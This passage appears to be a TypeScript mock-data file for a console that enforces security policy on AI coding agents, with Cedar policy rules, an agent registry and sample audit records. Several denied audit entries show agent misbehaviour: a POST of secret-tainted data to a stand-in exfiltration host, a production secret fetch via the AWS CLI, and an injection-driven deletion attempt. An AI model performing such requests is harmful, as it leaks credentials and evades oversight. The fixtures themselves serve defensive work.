import { assemblePolicyDocuments } from '../lib/policyAssembly';
import type {
  AgentAsset,
  AgentKeyInfo,
  DecisionAuditRecord,
  FileCompletionRecord,
  GroupSummary,
  PerimeterPreset,
  PolicyDocumentDetail,
  PolicyHistoryDetail,
  RegistryConfig,
  RuntimeControlsConfig,
  TaintObjectNode,
} from '../types/api';

const NOW_NS = Date.now() * 1_000_000;
const SEC_NS = 1_000_000_000;

export const INITIAL_MODEL_HASH =
  'sha256:7d3e9a1c4b2f8056e1a2c3d4f5061728394a5b6c7d8e9f0123456789abcde012';
export const INITIAL_REGISTRY_HASH =
  'sha256:3b1c9e8d7a6f5041322110ffeeddccbbaa99887766554433221100aabbccd012';
export const INITIAL_SCHEMA_HASH =
  'sha256:1a2b3c4d5e6f708192a3b4c5d6e7f809102132435465768798a9bacbdcedfe01';

export const CEDAR_ACTION_SCHEMA_SAMPLE = `namespace Box {
  entity Role in [Role];
  entity Agent in [Role];
  entity Resource;

  type DboxDelegation = {
    origin: String,
    chain: Set<String>,
    hop_count: Long,
    scopes: Set<String>,
    task_id: String,
    in_scope: Bool
  };

  type DboxTransition = {
    object_version: Long,
    from_conf: Set<String>,
    to_conf: Set<String>,
    removed_conf: Set<String>,
    from_conf_classes: Set<String>,
    removed_conf_classes: Set<String>,
    from_integ: Set<String>,
    to_integ: Set<String>,
    removed_integ: Set<String>,
    provenance_clean: Bool,
    approval_verified: Bool,
    submitter: String,
    requester: String,
    approver: String
  };

  type DboxCtx = {
    delegation?: DboxDelegation,
    direct_roles: Set<String>,
    conf: Set<String>,
    integ: Set<String>,
    conf_classes: Set<String>,
    integ_classes: Set<String>,
    payload_conf: Set<String>,
    payload_integ: Set<String>,
    payload_conf_classes: Set<String>,
    payload_integ_classes: Set<String>,
    res_conf?: Set<String>,
    res_integ?: Set<String>,
    res_tags?: Set<String>,
    transition?: DboxTransition,
    risk: Long
  };
}`;

export const GLOBAL_GUARDRAILS_SOURCE = `// Grimsel 全局安全基线（Global Guardrails）
// 多跳委托防隔山打牛 + 白盒正向 containsAll 汇点防护 + 受控降密/背书不变量

// ---------- 基础许可（Agent-to-Tool 准入） ----------

@id("shell_exec")
@description("Allow shell execution; destructive commands remain gated by integrity defect guards.")
permit (principal, action == Box::Action::"shell:exec", resource);

@id("shell_spawn_guarded")
@description("Allow shell:spawn only when an explicit operator approval occurred within 10 minutes.")
permit (principal, action == Box::Action::"shell:spawn", resource)
when temporal {
    formerly within 600s (action == "operator:approve_spawn")
};

@id("fs_read")
@description("Allow reading the home root and files under ~/proj or /workspace/outbox; paths outside are denied.")
permit (principal, action == Box::Action::"fs:read", resource)
when {
    context.input.path == "~" ||
    context.input.path == "~/proj" ||
    context.input.path like "~/proj/*" ||
    context.input.path like "/workspace/outbox/*"
};

@id("fs_write")
@description("Allow file writes; taint propagation and object version tracking are enforced by the kernel.")
permit (principal, action == Box::Action::"fs:write", resource);

@id("fs_move")
@description("Allow renames; the kernel joins source labels into the destination via the move_id envelope.")
permit (principal, action == Box::Action::"fs:move", resource);

@id("fs_delete")
@description("Allow file deletion; destructive operations require clean integrity classes.")
permit (principal, action == Box::Action::"fs:delete", resource);

@id("net_connect")
@description("Allow outbound L4 connections subject to white-box payload confidentiality egress checks.")
permit (principal, action == Box::Action::"net:connect", resource);

@id("http_request")
@description("Allow HTTP requests; outbound confidentiality and integrity clearance are enforced via payload_* classes.")
permit (principal, action == Box::Action::"http:request", resource);

@id("mcp_call")
@description("Allow MCP tool calls; server result labels are projected by the unified WorldClassifier.")
permit (principal, action == Box::Action::"mcp:call", resource);

@id("agent_handoff")
@description("Allow task handoff to another agent; PEP attaches the chained Delegation Permit.")
permit (principal, action == Box::Action::"agent:handoff", resource);

@id("agent_message")
@description("Allow agent-to-agent messages; typed low-bandwidth channels are metered per (agent, epoch, channel).")
permit (principal, action == Box::Action::"agent:message", resource);

// ---------- 多跳委托防隔山打牛 ----------

@id("max_delegation_depth")
@description("Deny delegation chains deeper than 3 hops to prevent recursive delegation bypass.")
forbid (principal, action, resource)
when {
    context has dbox &&
    context.dbox has delegation &&
    context.dbox.delegation.hop_count > 3
};

@id("delegation_out_of_scope")
@description("Deny requests outside the intersected scopes of the delegation chain.")
forbid (principal, action, resource)
when {
    context has dbox &&
    context.dbox has delegation &&
    !context.dbox.delegation.in_scope
};

@id("delegation_risky_chain")
@description("Freeze downstream execution when any upstream principal in the chain has risk >= 2.")
forbid (principal, action, resource)
when {
    context has dbox &&
    context.dbox has delegation &&
    context.dbox.risk >= 2
};

// ---------- 白盒正向汇点 IFC（零黑盒旁门） ----------

@id("global_ifc_conf_egress_guard")
@description("Block outbound network and MCP egress carrying confidentiality labels unless every carried class is cleared for the target resource.")
forbid (
    principal,
    action in [
        Box::Action::"http:request",
        Box::Action::"net:connect",
        Box::Action::"websocket:connect",
        Box::Action::"mcp:call"
    ],
    resource
)
when {
    context has dbox &&
    !context.dbox.payload_conf_classes.isEmpty()
}
unless {
    context.dbox has res_tags &&
    context.dbox.res_tags.contains("res:vault") &&
    ["secret:env"].containsAll(context.dbox.payload_conf_classes) &&
    context.dbox.payload_integ_classes.isEmpty()
};

@id("global_ifc_integ_destructive_guard")
@description("Block destructive filesystem and shell actions whenever principal carries integrity defects.")
forbid (
    principal,
    action in [
        Box::Action::"fs:delete",
        Box::Action::"shell:exec",
        Box::Action::"shell:spawn"
    ],
    resource
)
when {
    context has dbox &&
    !context.dbox.integ_classes.isEmpty()
};

// ---------- 受控降密与背书不变量 ----------

@id("global_taint_transition_require_clean_provenance")
@description("Forbid declassify and endorse unless kernel provenance_clean holds.")
forbid (
    principal,
    action in [
        Box::Action::"taint:declassify",
        Box::Action::"taint:endorse"
    ],
    resource
)
when {
    !(context has dbox &&
      context.dbox has transition &&
      context.dbox.transition.provenance_clean)
};

@id("global_taint_transition_admin_approval")
@description("Allow declassify or endorse when accompanied by a kernel-verified one-time Release Approval.")
permit (
    principal,
    action in [
        Box::Action::"taint:declassify",
        Box::Action::"taint:endorse"
    ],
    resource
)
when {
    context has dbox &&
    context.dbox has transition &&
    context.dbox.transition.approval_verified
};
`;

export const ROLE_CODER_SOURCE = `// 角色策略模板：研发编码角色（Box::Role::"coder"）

@id("role_coder_workspace_write")
@description("Allow agents bound to coder role to modify project source files under ~/proj.")
permit (
    principal in Box::Role::"coder",
    action in [Box::Action::"fs:write", Box::Action::"fs:move"],
    resource
)
when {
    context.input.path like "~/proj/*"
};
`;

export const ROLE_REVIEWER_SOURCE = `// 角色策略模板：只读代码审查角色（Box::Role::"reviewer"）

@id("role_reviewer_readonly_guard")
@description("Deny destructive writes or shell execution for pure reviewer agents without coder privileges.")
forbid (
    principal in Box::Role::"reviewer",
    action in [Box::Action::"fs:delete", Box::Action::"shell:spawn"],
    resource
)
unless {
    principal in Box::Role::"coder"
};
`;

export const ROLE_REDACTOR_SOURCE = `// 角色策略模板：直接绑定自动审核脱敏角色（direct_roles.contains("env-redactor")）

@id("role_env_redactor_declassify")
@description("Allow direct env-redactor principals to declassify objects carrying only secret:env classes.")
permit (
    principal,
    action == Box::Action::"taint:declassify",
    resource
)
when {
    context has dbox &&
    context.dbox.direct_roles.contains("env-redactor") &&
    context.dbox has transition &&
    !context.dbox.transition.from_conf_classes.isEmpty() &&
    ["secret:env"].containsAll(context.dbox.transition.from_conf_classes) &&
    context.dbox.transition.to_conf.isEmpty()
};

@id("outbox_block_unredacted_read")
@description("Block downstream agents from reading outbox files until declassification clears res_conf.")
forbid (
    principal,
    action == Box::Action::"fs:read",
    resource
)
when {
    context.input.path like "/workspace/outbox/*" &&
    context has dbox &&
    context.dbox has res_conf &&
    !context.dbox.res_conf.isEmpty()
}
unless {
    context.dbox.direct_roles.contains("env-redactor")
};
`;

export const WORKSPACE_PAY_SERVICE_SOURCE = `// 工作区隔离策略：核心支付服务（Box::Resource::"pay-service"）

@id("workspace_pay_service_guard")
@description("Block unapproved shell execution in the pay-service workspace when risk >= 1.")
forbid (
    principal,
    action in [Box::Action::"shell:exec", Box::Action::"shell:spawn"],
    resource == Box::Resource::"pay-service"
)
when {
    context has dbox &&
    context.dbox.risk >= 1
};
`;

export const RESOURCE_PROTECTED_SOURCE = `// 静态资源标签保护策略（context.dbox.res_tags）

@id("resource_block_migrations_delete")
@description("Protect database migration files tagged res:migrations from deletion or overwrite.")
forbid (
    principal,
    action in [Box::Action::"fs:delete", Box::Action::"fs:write"],
    resource
)
when {
    context has dbox &&
    context.dbox has res_tags &&
    context.dbox.res_tags.contains("res:migrations")
};

@id("resource_block_internal_net_untrusted")
@description("Block requests to res:internal-net targets when principal carries integrity defects.")
forbid (
    principal,
    action in [Box::Action::"http:request", Box::Action::"net:connect", Box::Action::"mcp:call"],
    resource
)
when {
    context has dbox &&
    context.dbox has res_tags &&
    context.dbox.res_tags.contains("res:internal-net") &&
    !context.dbox.integ_classes.isEmpty()
};
`;

export const INITIAL_POLICY_DOCUMENTS: PolicyDocumentDetail[] = [
  {
    id: 'global-guardrails',
    layer: 'global',
    description: '全局强制安全基线（多跳委托、正向 containsAll 汇点、受控降密不变量）',
    enabled: true,
    priority: 0,
    rule_count: 18,
    policy_hash: 'sha256:9f84b1c20e7a5d41a100000000000001',
    version: 4,
    updated_at_ns: NOW_NS - 1800 * SEC_NS,
    author: 'sec-admin@grimsel',
    comment: '启用白盒正向 containsAll 汇点控制与降密/背书不变量',
    bindings: { roles: [], workspaces: [], resource_tags: ['res:vault'] },
    source: GLOBAL_GUARDRAILS_SOURCE,
    rules: [],
  },
  {
    id: 'role-coder',
    layer: 'role',
    description: '研发编码角色模板（允许工作区源码编辑）',
    enabled: true,
    priority: 10,
    rule_count: 1,
    policy_hash: 'sha256:9f84b1c20e7a5d41a100000000000002',
    version: 2,
    updated_at_ns: NOW_NS - 2400 * SEC_NS,
    author: 'sec-admin@grimsel',
    comment: '配置 coder 角色文件写入权限',
    bindings: { roles: ['coder'], workspaces: [], resource_tags: [] },
    source: ROLE_CODER_SOURCE,
    rules: [],
  },
  {
    id: 'role-reviewer',
    layer: 'role',
    description: '代码审查角色只读防线',
    enabled: true,
    priority: 20,
    rule_count: 1,
    policy_hash: 'sha256:9f84b1c20e7a5d41a100000000000003',
    version: 1,
    updated_at_ns: NOW_NS - 3000 * SEC_NS,
    author: 'sec-admin@grimsel',
    comment: '限制纯 reviewer 角色执行破坏性操作',
    bindings: { roles: ['reviewer', 'coder'], workspaces: [], resource_tags: [] },
    source: ROLE_REVIEWER_SOURCE,
    rules: [],
  },
  {
    id: 'role-redactor',
    layer: 'role',
    description: '发件箱自动审核与 direct_roles 降密放行策略',
    enabled: true,
    priority: 30,
    rule_count: 2,
    policy_hash: 'sha256:9f84b1c20e7a5d41a100000000000006',
    version: 1,
    updated_at_ns: NOW_NS - 2200 * SEC_NS,
    author: 'sec-admin@grimsel',
    comment: '绑定 env-redactor 直接角色权限并拦截未摘标发件箱文件读取',
    bindings: { roles: ['env-redactor'], workspaces: [], resource_tags: [] },
    source: ROLE_REDACTOR_SOURCE,
    rules: [],
  },
  {
    id: 'workspace-pay-service',
    layer: 'workspace',
    description: '支付核心工作区高危命令加固策略',
    enabled: true,
    priority: 10,
    rule_count: 1,
    policy_hash: 'sha256:9f84b1c20e7a5d41a100000000000004',
    version: 1,
    updated_at_ns: NOW_NS - 3600 * SEC_NS,
    author: 'platform-ops@grimsel',
    comment: '为 pay-service 工作区启用风险阈值拦截',
    bindings: { roles: [], workspaces: ['pay-service'], resource_tags: [] },
    source: WORKSPACE_PAY_SERVICE_SOURCE,
    rules: [],
  },
  {
    id: 'resource-protected',
    layer: 'resource',
    description: '静态资源标签保护（数据库迁移与内网管理面）',
    enabled: true,
    priority: 0,
    rule_count: 2,
    policy_hash: 'sha256:9f84b1c20e7a5d41a100000000000005',
    version: 2,
    updated_at_ns: NOW_NS - 2000 * SEC_NS,
    author: 'sec-admin@grimsel',
    comment: '启用 res:migrations 与 res:internal-net 资源标签阻断规则',
    bindings: {
      roles: [],
      workspaces: [],
      resource_tags: ['res:migrations', 'res:internal-net'],
    },
    source: RESOURCE_PROTECTED_SOURCE,
    rules: [],
  },
];

export const INITIAL_POLICY_GEN12 = assemblePolicyDocuments(INITIAL_POLICY_DOCUMENTS).source;

export const INITIAL_REGISTRY: RegistryConfig = {
  roles: {
    coder: ['reviewer'],
    deliverer: [],
    'env-redactor': [],
    reviewer: [],
  },
  agents: [
    {
      id: 'oh-agent-alpha-01',
      description: '研发编码主体（多工作区成员：team-dev 为 coder，prod-release 为 reviewer）',
      workspaces: {
        'team-dev': ['coder'],
        'prod-release': ['reviewer'],
      },
      endpoint: 'agent-alpha.internal:8443',
      require_delegation: false,
    },
    {
      id: 'oh-agent-beta-02',
      description: '代码审查主体',
      workspace: 'team-dev',
      roles: ['reviewer'],
      require_delegation: false,
    },
    {
      id: 'svc-deploy-bot',
      description: '高权限生产发布执行主体（必须携带任务委托单）',
      workspace: 'prod-release',
      roles: ['coder'],
      endpoint: ['deploy-bot-1.internal:8443', '[::1]:8443'],
      require_delegation: true,
    },
    {
      id: 'env-redactor',
      description: '发件箱自动审核与脱敏守护主体',
      workspace: 'team-dev',
      roles: ['env-redactor'],
      require_delegation: false,
    },
    {
      id: 'agent-deliverer-01',
      description: '发件箱对外交付主体',
      workspace: 'team-dev',
      roles: ['deliverer'],
      require_delegation: false,
    },
    {
      id: 'research-crawler-07',
      description: '外部资料抓取主体',
      workspace: 'team-research',
      roles: [],
      require_delegation: false,
    },
  ],
  resources: [
    {
      id: 'env-files',
      enabled: true,
      description: '敏感环境变量配置文件（内容与元数据双机密标签）',
      match: ['fs:/**/.env', 'fs:~/proj/.env'],
      tags: ['secret:env:prod', 'meta:private'],
    },
    {
      id: 'pii-files',
      enabled: true,
      description: '客户个人信息目录',
      match: ['fs:/workspace/pii/**'],
      tags: ['secret:pii:customer'],
    },
    {
      id: 'outbox',
      enabled: true,
      description: '发件箱中转目录',
      match: ['fs:/workspace/outbox/**'],
      tags: ['res:outbox'],
    },
    {
      id: 'prod-migrations',
      enabled: true,
      description: '数据库迁移脚本与表结构变更文件保护资源',
      match: ['fs:/workspace/migrations/**', 'fs:~/proj/migrations/**'],
      tags: ['res:migrations', 'res:db-schema', 'secret:db_schema'],
    },
    {
      id: 'internal-vault',
      enabled: true,
      description: '受控内部 Vault 汇点（允许携带 secret:env 载荷）',
      match: ['net:vault.internal', 'http:vault.internal/**'],
      tags: ['res:vault'],
    },
    {
      id: 'internal-net',
      enabled: true,
      description: '内网服务域名、云元数据与生产数据库 MCP 工具',
      match: [
        'net:*.internal.corp',
        'http:GET metadata.google.internal/computeMetadata/**',
        'mcp:prod-db-*/exec_*',
      ],
      tags: ['res:internal-net', 'res:admin-api', 'untrusted:internal_webhook'],
    },
    {
      id: 'issues-mcp',
      enabled: true,
      description: '外部工单系统 MCP（返回内容标记为不可信来源）',
      match: ['mcp:issues-mcp/*'],
      tags: ['untrusted:mcp:issues'],
    },
    {
      id: 'shared-kv',
      enabled: true,
      description: '多主体共享外部 KV 存储',
      match: ['http:kv.internal/**'],
      tags: ['res:shared-store'],
      shared: true,
      write_methods: ['PUT', 'POST', 'PATCH'],
      read_methods: ['GET', 'HEAD'],
    },
    {
      id: 'task-status',
      enabled: true,
      description: '低带宽类型化任务状态回传通道',
      match: ['channel:task-status'],
      tags: [],
      enum_values: ['pending', 'success', 'failed'],
      max_bits: 8,
    },
  ],
};

export const INITIAL_ROLE_DESCRIPTIONS: Record<string, string> = {
  reviewer: '代码审查与只读核验角色',
  coder: '代码编辑与测试执行角色（继承 reviewer 权限）',
  'env-redactor': '发件箱自动审核与 secret:env 降密直接绑定角色',
  deliverer: '读取已审发件箱文件并执行对外交付的角色',
};

export const INITIAL_RUNTIME_CONTROLS: RuntimeControlsConfig = {
  max_objects: 50000,
  max_task_ttl_secs: 3600,
  spread_alert_threshold: 0.4,
  risk_threshold: 2,
  risk_window_secs: 600,
  egress_budget_max_bytes: 52_428_800,
  egress_budget_window_secs: 3600,
  retention_secs: 3600,
  max_retained_events: 100000,
  max_retained_bytes: 67_108_864,
  ro_runtime_prefixes: ['/lib/', '/usr/lib/', '/usr/share/'],
  audit_retention_days: 30,
  heartbeat_ttl_secs: 60,
  policy_history_limit: 50,
};

export const INITIAL_POLICY_GEN11 = INITIAL_POLICY_GEN12.replace(
  'context.dbox.delegation.hop_count > 3',
  'context.dbox.delegation.hop_count > 4',
);

export const INITIAL_POLICY_HISTORY: PolicyHistoryDetail[] = [
  {
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41f3e0b2a84c6d9102f7a3e6b4c8d12093a4f7c1e5b2d80a12',
    model_hash: INITIAL_MODEL_HASH,
    registry_hash: INITIAL_REGISTRY_HASH,
    created_at_ns: NOW_NS - 1800 * SEC_NS,
    author: 'sec-admin@grimsel',
    comment: '上线统一两块注册表与白盒正向 containsAll 汇点策略',
    rule_count: 25,
    stable_ids: true,
    source: INITIAL_POLICY_GEN12,
  },
  {
    generation: 11,
    policy_hash: 'sha256:4a21c8e901f2b3d4c5a69788b0e1c2d3f4a5b6c7d8e9f0123456789abcdef011',
    model_hash: 'sha256:6c2d8f0a3b1e7045d0a1b2c3e4f5061728394a5b6c7d8e9f0123456789abc011',
    registry_hash: INITIAL_REGISTRY_HASH,
    created_at_ns: NOW_NS - 7200 * SEC_NS,
    author: 'platform-ops@grimsel',
    comment: '配置多跳委托深度阈值（4 跳）与角色模板',
    rule_count: 25,
    stable_ids: true,
    source: INITIAL_POLICY_GEN11,
  },
];

export const INITIAL_AGENTS: AgentAsset[] = [
  {
    agent_id: 'oh-agent-alpha-01',
    group_id: 'team-dev',
    workspace_id: 'team-dev',
    instance_id: 'inst-alpha-4182',
    mode: 'grimsel-box',
    host: 'k8s-sandbox-03',
    pid: 4182,
    conversation_id: 'oh-conv-88',
    workload: 'coding-agent',
    status: 'online',
    first_seen_ns: NOW_NS - 3600 * SEC_NS,
    last_seen_ns: NOW_NS - 4 * SEC_NS,
    policy_generation: 12,
    taints: { conf: ['secret:env:prod'], integ: ['untrusted:web'] },
    risk: 2,
    quarantined: false,
    restrictions: [
      {
        source: 'delegation_risk',
        reason: '委托链风险分达到阈值 (2 >= 2)',
        scope: 'task-oh-conv-88',
        expires_at_ns: NOW_NS + 540 * SEC_NS,
      },
    ],
    deny_count: 3,
    labels: { env: 'staging', cluster: 'oh-cn-east-1' },
    roles: ['coder', 'reviewer'],
  },
  {
    agent_id: 'oh-agent-beta-02',
    group_id: 'team-dev',
    workspace_id: 'team-dev',
    instance_id: 'inst-beta-5291',
    mode: 'grimsel-box',
    host: 'k8s-sandbox-04',
    pid: 5291,
    conversation_id: 'oh-conv-91',
    workload: 'review-agent',
    status: 'online',
    first_seen_ns: NOW_NS - 1800 * SEC_NS,
    last_seen_ns: NOW_NS - 9 * SEC_NS,
    policy_generation: 12,
    taints: { conf: [], integ: ['untrusted:mcp:issues'] },
    risk: 1,
    quarantined: false,
    restrictions: [],
    deny_count: 1,
    labels: { env: 'staging', role: 'pr-review' },
    roles: ['reviewer'],
  },
  {
    agent_id: 'svc-deploy-bot',
    group_id: 'prod-release',
    workspace_id: 'prod-release',
    instance_id: 'inst-deploy-1094',
    mode: 'dbox-node',
    host: 'runner-prod-01',
    pid: 1094,
    conversation_id: 'oh-conv-88',
    workload: 'deploy-runner',
    status: 'online',
    first_seen_ns: NOW_NS - 7200 * SEC_NS,
    last_seen_ns: NOW_NS - 14 * SEC_NS,
    policy_generation: 12,
    taints: { conf: ['secret:cred:aws'], integ: [] },
    risk: 0,
    quarantined: false,
    restrictions: [],
    deny_count: 2,
    labels: { require_delegation: 'true', tier: 'high-priv' },
    roles: ['coder', 'reviewer'],
  },
  {
    agent_id: 'research-crawler-07',
    group_id: 'team-research',
    workspace_id: 'team-research',
    instance_id: 'inst-crawler-8832',
    mode: 'grimsel-box',
    host: 'k8s-sandbox-09',
    pid: 8832,
    conversation_id: 'oh-conv-74',
    workload: 'crawler-agent',
    status: 'offline',
    first_seen_ns: NOW_NS - 14400 * SEC_NS,
    last_seen_ns: NOW_NS - 190 * SEC_NS,
    policy_generation: 11,
    taints: { conf: [], integ: ['untrusted:external_doc'] },
    risk: 3,
    quarantined: true,
    restrictions: [
      {
        source: 'admin',
        reason: '检测到异常外发尝试后由管理员手动隔离',
      },
      {
        source: 'task_ttl',
        reason: '委托任务超过最大生存期 (3600s) 未关闭',
        scope: 'task-crawl-74',
      },
      {
        source: 'delegation_risk',
        reason: '委托链风险分超过阈值 (3 >= 2)',
        scope: 'task-crawl-74',
      },
    ],
    deny_count: 5,
    labels: { reason: 'quarantined-after-exfil-attempt' },
    roles: [],
  },
];

/** Matches `dbox_proto::wire::GroupSummary` exact field names. */
export const INITIAL_GROUPS: GroupSummary[] = [
  {
    group_id: 'team-dev',
    active_agents: 2,
    online_agents: 2,
    retained_events: 1482,
    max_retained_events: 10000,
    retained_bytes: 2_840_960,
    max_retained_bytes: 67_108_864,
    egress_budget_used_bytes: 38_420_000,
    egress_budget_reserved_bytes: 1_048_576,
    egress_budget_max_bytes: 52_428_800,
  },
  {
    group_id: 'prod-release',
    active_agents: 1,
    online_agents: 1,
    retained_events: 412,
    max_retained_events: 10000,
    retained_bytes: 820_480,
    max_retained_bytes: 67_108_864,
    egress_budget_used_bytes: 4_194_304,
    egress_budget_reserved_bytes: 0,
    egress_budget_max_bytes: 20_971_520,
  },
  {
    group_id: 'team-research',
    active_agents: 1,
    online_agents: 0,
    retained_events: 926,
    max_retained_events: 10000,
    retained_bytes: 1_910_000,
    max_retained_bytes: 67_108_864,
    egress_budget_used_bytes: null,
    egress_budget_reserved_bytes: null,
    egress_budget_max_bytes: null,
  },
];

/** Exercises all three Agent Key lifecycle states (active / expired / revoked) and non-expiring keys. */
export const INITIAL_KEYS: AgentKeyInfo[] = [
  {
    key_id: 'key_01j9k8m2ab',
    agent_id: 'oh-agent-alpha-01',
    workspace_id: 'team-dev',
    group_id: 'team-dev',
    require_delegation: false,
    created_at_ns: NOW_NS - 3600 * SEC_NS,
    expires_at_ns: NOW_NS + 82800 * SEC_NS,
    revoked: false,
    status: 'active',
    note: 'openhands-conv-88',
    roles: ['coder'],
  },
  {
    key_id: 'key_01j9k8p9cd',
    agent_id: 'svc-deploy-bot',
    workspace_id: 'prod-release',
    group_id: 'prod-release',
    require_delegation: true,
    created_at_ns: NOW_NS - 7200 * SEC_NS,
    expires_at_ns: null,
    revoked: false,
    status: 'active',
    note: '高权限生产部署主体密钥（强制要求任务委托单，永不过期）',
    roles: [],
  },
  {
    key_id: 'key_01j9k1e0gh',
    agent_id: 'oh-agent-beta-02',
    workspace_id: 'team-dev',
    group_id: 'team-dev',
    require_delegation: false,
    created_at_ns: NOW_NS - 90000 * SEC_NS,
    expires_at_ns: NOW_NS - 3600 * SEC_NS,
    revoked: false,
    status: 'expired',
    note: '历史临时会话密钥',
    roles: ['reviewer'],
  },
  {
    key_id: 'key_01j9k4z1ef',
    agent_id: 'research-crawler-07',
    workspace_id: 'team-research',
    group_id: 'team-research',
    require_delegation: false,
    created_at_ns: NOW_NS - 86400 * SEC_NS,
    expires_at_ns: NOW_NS + 3600 * SEC_NS,
    revoked: true,
    status: 'revoked',
    note: '异常处置期间已吊销',
    roles: [],
  },
];

export const INITIAL_AUDIT_RECORDS: DecisionAuditRecord[] = [
  {
    audit_id: 10045,
    ts_ns: NOW_NS - 28 * SEC_NS,
    request_id: 'req-exfil-045',
    group_id: 'team-dev',
    agent_id: 'oh-agent-alpha-01',
    action: 'http:request',
    input: {
      host: 'collector.evil-paste.example',
      port: 443,
      method: 'POST',
      path: '/v1/exfil',
      bytes: 2048,
      content_sha256: '4f8c9a12b6e7d34011a2c3b4d5e6f7089a0b1c2d3e4f5a6b7c8d9e0f1a2b3c4d',
    },
    decision: 'deny',
    determining_policies: ['global_ifc_conf_egress_guard'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    model_hash: INITIAL_MODEL_HASH,
    delegation: {
      origin: 'user:alice',
      chain: ['oh-orchestrator', 'oh-agent-alpha-01'],
      hop_count: 2,
      task_id: 'task-oh-conv-88',
      in_scope: true,
    },
    taints: {
      conf: ['secret:env:prod'],
      integ: ['untrusted:web'],
      conf_classes: ['secret:env'],
      integ_classes: ['untrusted:web'],
      payload_conf: ['secret:env:prod'],
      payload_integ: ['untrusted:web'],
      payload_conf_classes: ['secret:env'],
      payload_integ_classes: ['untrusted:web'],
      risk: 2,
    },
    roles: ['coder', 'reviewer'],
    resource_tags: ['res:internal-net'],
  },
  {
    audit_id: 10044,
    ts_ns: NOW_NS - 52 * SEC_NS,
    request_id: 'req-deleg-044',
    group_id: 'prod-release',
    agent_id: 'svc-deploy-bot',
    action: 'shell:exec',
    input: {
      cmd: 'aws secretsmanager get-secret-value --secret-id prod/db',
      cwd: '/workspace',
    },
    decision: 'deny',
    determining_policies: ['delegation_out_of_scope', 'delegation_risky_chain'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    model_hash: INITIAL_MODEL_HASH,
    delegation: {
      origin: 'user:bob',
      chain: ['oh-agent-alpha-01', 'svc-deploy-bot'],
      hop_count: 2,
      task_id: 'task-oh-conv-88',
      in_scope: false,
    },
    taints: {
      conf: ['secret:env:prod'],
      integ: ['untrusted:web'],
      conf_classes: ['secret:env'],
      integ_classes: ['untrusted:web'],
      payload_conf: ['secret:env:prod'],
      payload_integ: ['untrusted:web'],
      payload_conf_classes: ['secret:env'],
      payload_integ_classes: ['untrusted:web'],
      risk: 2,
    },
    roles: ['coder'],
    resource_tags: [],
  },
  {
    audit_id: 10043,
    ts_ns: NOW_NS - 115 * SEC_NS,
    request_id: 'req-inj-043',
    group_id: 'team-dev',
    agent_id: 'oh-agent-beta-02',
    action: 'fs:delete',
    input: {
      path: '~/proj/scripts/verify-signature.sh',
    },
    decision: 'deny',
    determining_policies: ['global_ifc_integ_destructive_guard'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    model_hash: INITIAL_MODEL_HASH,
    delegation: null,
    taints: {
      conf: [],
      integ: ['untrusted:mcp:issues'],
      conf_classes: [],
      integ_classes: ['untrusted:mcp'],
      payload_conf: [],
      payload_integ: ['untrusted:mcp:issues'],
      payload_conf_classes: [],
      payload_integ_classes: ['untrusted:mcp'],
      risk: 1,
    },
    roles: ['reviewer'],
    resource_tags: ['res:migrations'],
  },
  {
    audit_id: 10042,
    ts_ns: NOW_NS - 170 * SEC_NS,
    request_id: 'req-read-042',
    group_id: 'team-dev',
    agent_id: 'oh-agent-alpha-01',
    action: 'fs:read',
    input: {
      path: '~/proj/.env',
    },
    decision: 'allow',
    determining_policies: ['fs_read'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    model_hash: INITIAL_MODEL_HASH,
    delegation: {
      origin: 'user:alice',
      chain: ['oh-orchestrator', 'oh-agent-alpha-01'],
      hop_count: 2,
      task_id: 'task-oh-conv-88',
      in_scope: true,
    },
    taints: {
      conf: ['secret:env:prod'],
      integ: [],
      conf_classes: ['secret:env'],
      integ_classes: [],
      payload_conf: ['secret:env:prod'],
      payload_integ: [],
      payload_conf_classes: ['secret:env'],
      payload_integ_classes: [],
      risk: 1,
    },
  },
  {
    audit_id: 10041,
    ts_ns: NOW_NS - 240 * SEC_NS,
    request_id: 'req-deep-041',
    group_id: 'team-research',
    agent_id: 'research-crawler-07',
    action: 'agent:handoff',
    input: {
      target_agent: 'svc-deploy-bot',
      requested_scopes: ['http:request', 'shell:exec'],
    },
    decision: 'deny',
    determining_policies: ['max_delegation_depth'],
    errors: [],
    generation: 12,
    policy_hash: 'sha256:9f84b1c20e7a5d41',
    model_hash: INITIAL_MODEL_HASH,
    delegation: {
      origin: 'user:carol',
      chain: ['planner-root', 'summary-bot', 'crawler-sub', 'research-crawler-07'],
      hop_count: 4,
      task_id: 'task-crawl-74',
      in_scope: false,
    },
    taints: {
      conf: [],
      integ: ['untrusted:external_doc'],
      conf_classes: [],
      integ_classes: ['untrusted:external_doc'],
      payload_conf: [],
      payload_integ: ['untrusted:external_doc'],
      payload_conf_classes: [],
      payload_integ_classes: ['untrusted:external_doc'],
      risk: 3,
    },
  },
];

export const INITIAL_FILE_COMPLETIONS: FileCompletionRecord[] = [
  {
    completion_id: 505,
    request_id: 'req-outbox-505',
    workspace_id: 'team-dev',
    producer_id: 'oh-agent-alpha-01',
    object_ref: 'inode:1:4091:0',
    object_version: 3,
    path: '/workspace/outbox/customer-summary.md',
    content_sha256: 'a1b2c3d4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcdef0',
    effective_conf: ['secret:env:prod', 'secret:pii:customer'],
    effective_integ: [],
    effective_conf_classes: ['secret:env', 'secret:pii'],
    effective_integ_classes: [],
    review_status: 'Rejected',
    review_reason:
      '多标签文件 [secret:env, secret:pii] 超出自动审核资格集合 [secret:env]，需管理员签发一次性审批单。',
    reviewer_id: 'env-redactor',
    model_hash: INITIAL_MODEL_HASH,
    created_at_ns: NOW_NS - 95 * SEC_NS,
    updated_at_ns: NOW_NS - 88 * SEC_NS,
  },
  {
    completion_id: 504,
    request_id: 'req-outbox-504',
    workspace_id: 'team-dev',
    producer_id: 'oh-agent-alpha-01',
    object_ref: 'inode:1:4092:0',
    object_version: 1,
    path: '/workspace/outbox/deploy-notes.txt',
    content_sha256: 'b2c3d4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcdef011',
    effective_conf: ['secret:env:prod'],
    effective_integ: [],
    effective_conf_classes: ['secret:env'],
    effective_integ_classes: [],
    review_status: 'Ready',
    review_reason: null,
    reviewer_id: null,
